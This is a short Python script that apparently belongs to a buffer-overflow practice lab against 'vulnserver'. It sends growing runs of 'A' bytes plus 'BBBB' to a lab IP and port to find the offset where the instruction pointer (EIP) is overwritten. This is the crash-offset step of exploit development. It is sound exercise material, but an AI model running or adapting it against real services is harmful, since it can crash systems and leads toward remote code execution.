#!/usr/bin/python3
import socket

TARGET_IP   = '10.10.4.64'  # Your vulnserver IP
TARGET_PORT = 9999          # Your vulnserver Port

# Test from crash point with finer steps
for offset in range(140, 160, 1):
    payload = b"A" * offset + b"BBBB"  # BBBB overwrites EIP
    
    print(f"Testing offset {offset}...")
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        s.connect((TARGET_IP, TARGET_PORT))
        s.send(payload)
        s.recv(1024)
        s.close()
        print(f"  → [SAFE] {offset} bytes")
    except:
        print(f"  → CRASH at {offset} bytes - CHECK SERVER EIP!")
        print(f"    Exact offset likely: {offset}")
        break
